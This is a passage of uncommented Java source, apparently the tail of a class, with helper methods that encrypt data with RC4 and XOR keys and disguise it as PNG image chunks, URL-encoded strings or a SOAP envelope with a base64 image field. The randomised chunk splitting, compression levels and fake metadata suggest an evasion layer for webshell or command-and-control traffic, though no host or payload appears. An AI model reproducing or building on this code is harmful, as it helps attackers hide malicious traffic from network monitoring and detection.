public static byte[] pngIdatChunk(byte[] data){try{java.util.Random rnd=new java.util.Random();java.io.ByteArrayOutputStream bos=new java.io.ByteArrayOutputStream();java.util.zip.Deflater def=new java.util.zip.Deflater(1+rnd.nextInt(9));def.setInput(data);def.finish();byte[] buf=new byte[1024];while(!def.finished()){bos.write(buf,0,def.deflate(buf));}def.end();byte[] z=bos.toByteArray();int pixels=Math.max(1,data.length/4);int w=Math.max(1,(int)Math.sqrt(pixels)+rnd.nextInt(3));int h=Math.max(1,(pixels+w-1)/w);java.io.ByteArrayOutputStream out=new java.io.ByteArrayOutputStream();out.write(new byte[]{(byte)0x89,0x50,0x4e,0x47,0x0d,0x0a,0x1a,0x0a});byte[] ihdr=new byte[13];ihdr[0]=(byte)(w>>24);ihdr[1]=(byte)(w>>16);ihdr[2]=(byte)(w>>8);ihdr[3]=(byte)w;ihdr[4]=(byte)(h>>24);ihdr[5]=(byte)(h>>16);ihdr[6]=(byte)(h>>8);ihdr[7]=(byte)h;ihdr[8]=8;ihdr[9]=6;java.util.zip.CRC32 crc=new java.util.zip.CRC32();byte[] ty=null;long v;ty="IHDR".getBytes();crc.reset();crc.update(ty);crc.update(ihdr);v=crc.getValue();out.write(new byte[]{0,0,0,13});out.write(ty);out.write(ihdr);out.write(new byte[]{(byte)(v>>24),(byte)(v>>16),(byte)(v>>8),(byte)v});if(rnd.nextBoolean()){ty="gAMA".getBytes();crc.reset();crc.update(ty);crc.update(new byte[]{0,0,(byte)0xb1,(byte)0x8f});v=crc.getValue();out.write(new byte[]{0,0,0,4});out.write(ty);out.write(new byte[]{0,0,(byte)0xb1,(byte)0x8f});out.write(new byte[]{(byte)(v>>24),(byte)(v>>16),(byte)(v>>8),(byte)v});}int parts=z.length==0?1:1+rnd.nextInt(Math.min(3,z.length));int start=0;for(int i=0;i<parts;i++){int end;if(i==parts-1){end=z.length;}else{int remain=z.length-start-(parts-i-1);end=start+1+rnd.nextInt(Math.max(1,remain-1));}byte[] part=java.util.Arrays.copyOfRange(z,start,end);ty="IDAT".getBytes();crc.reset();crc.update(ty);crc.update(part);v=crc.getValue();out.write(new byte[]{(byte)(part.length>>24),(byte)(part.length>>16),(byte)(part.length>>8),(byte)part.length});out.write(ty);out.write(part);out.write(new byte[]{(byte)(v>>24),(byte)(v>>16),(byte)(v>>8),(byte)v});start=end;}String[] keys={"Comment","Software","Source","Author"};int tn=rnd.nextInt(3);for(int i=0;i<tn;i++){byte[] txt=(keys[rnd.nextInt(keys.length)]+((char)0)+Integer.toHexString(rnd.nextInt())+Integer.toHexString(rnd.nextInt())).getBytes("ISO-8859-1");ty="tEXt".getBytes();crc.reset();crc.update(ty);crc.update(txt);v=crc.getValue();out.write(new byte[]{(byte)(txt.length>>24),(byte)(txt.length>>16),(byte)(txt.length>>8),(byte)txt.length});out.write(ty);out.write(txt);out.write(new byte[]{(byte)(v>>24),(byte)(v>>16),(byte)(v>>8),(byte)v});}ty="IEND".getBytes();crc.reset();crc.update(ty);v=crc.getValue();out.write(new byte[]{0,0,0,0});out.write(ty);out.write(new byte[]{(byte)(v>>24),(byte)(v>>16),(byte)(v>>8),(byte)v});return out.toByteArray();}catch(Exception e){return null;}}
public static byte[] pngIdatUnwrap(byte[] png){try{java.io.ByteArrayOutputStream idat=new java.io.ByteArrayOutputStream();int off=8;while(off+8<=png.length){int len=((png[off]&255)<<24)|((png[off+1]&255)<<16)|((png[off+2]&255)<<8)|(png[off+3]&255);boolean isIdat=png[off+4]==73&&png[off+5]==68&&png[off+6]==65&&png[off+7]==84;if(off+12+len>png.length){break;}if(isIdat){idat.write(png,off+8,len);}off+=12+len;}byte[] z=idat.toByteArray();java.io.ByteArrayOutputStream out=new java.io.ByteArrayOutputStream();java.util.zip.Inflater inf=new java.util.zip.Inflater();inf.setInput(z);byte[] buf=new byte[1024];while(!inf.finished()){out.write(buf,0,inf.inflate(buf));}inf.end();return out.toByteArray();}catch(Exception e){return null;}}
public static byte[] rc4(byte[] data){byte[] key=KEY_RC4;int[] s=new int[256];for(int i=0;i<256;i++){s[i]=i;}int j=0;for(int i=0;i<256;i++){j=(j+s[i]+(key[i%key.length]&0xff))&0xff;int t=s[i];s[i]=s[j];s[j]=t;}int i=0;j=0;byte[] out=new byte[data.length];for(int n=0;n<data.length;n++){i=(i+1)&0xff;j=(j+s[i])&0xff;int t=s[i];s[i]=s[j];s[j]=t;out[n]=(byte)(data[n]^s[(s[i]+s[j])&0xff]);}return out;}
public static byte[] urlEncode(byte[] data){StringBuilder sb=new StringBuilder(data.length*2);for(int i=0;i<data.length;i++){int b=data[i]&0xff;boolean keep=(b>='a'&&b<='z')||(b>='A'&&b<='Z')||(b>='0'&&b<='9')||b=='-'||b=='_'||b=='.'||b=='*';if(keep){sb.append((char)b);}else if(b==32){sb.append('+');}else{sb.append('%');String h=Integer.toHexString(b).toUpperCase();if(h.length()<2){sb.append('0');}sb.append(h);}}return sb.toString().getBytes(java.nio.charset.Charset.forName("UTF-8"));}
public static byte[] urlDecode(byte[] data){java.io.ByteArrayOutputStream bos=new java.io.ByteArrayOutputStream(data.length);for(int i=0;i<data.length;i++){int b=data[i]&0xff;if(b=='+'){bos.write(' ');continue;}if(b=='%'&&i+2<data.length){int hi=Character.digit((char)data[i+1],16);int lo=Character.digit((char)data[i+2],16);if(hi>=0&&lo>=0){bos.write((hi<<4)|lo);i+=2;continue;}}bos.write(b);}return bos.toByteArray();}
public static byte[] xmlEncode(byte[] data){try{String key=BIND_KEY;String p="data:image/png;base64,";String text=new String(data,"UTF-8");if(text.startsWith(p)){text=text.substring(p.length());}String nl=""+(char)10;String xml="<soap:Envelope xmlns:xsi=\"http://www.w3.org/2001/XMLSchema-instance\" xmlns:xsd=\"http://www.w3.org/2001/XMLSchema\" xmlns:soap=\"http://schemas.xmlsoap.org/soap/envelope/\">"+nl+"  <soap:Body>"+nl+"    <"+key+" xmlns=\"http://tempuri.org/\">"+nl+"    <"+key+"></"+key+">"+nl+"      <"+key+">"+p+text+"</"+key+">"+nl+"  </soap:Body>"+nl+"</soap:Envelope>";return xml.getBytes("UTF-8");}catch(Exception e){return null;}}
public static byte[] xmlDecode(byte[] data){try{String text=new String(data,"UTF-8");String p="data:image/png;base64,";int idx=text.indexOf(p);if(idx<0){return null;}int start=idx+p.length();int end=start;while(end<text.length()){char c=text.charAt(end);if((c>='A'&&c<='Z')||(c>='a'&&c<='z')||(c>='0'&&c<='9')||c=='+'||c=='/'||c=='='||c=='-'||c=='_'){end++;}else{break;}}return text.substring(start,end).getBytes("UTF-8");}catch(Exception e){return null;}}
public static byte[] xor(byte[] data){byte[] key=KEY_XOR;for(int i=0;i<data.length;i++){data[i]=(byte)(data[i]^key[(i+1)%key.length]);}return data;}
}
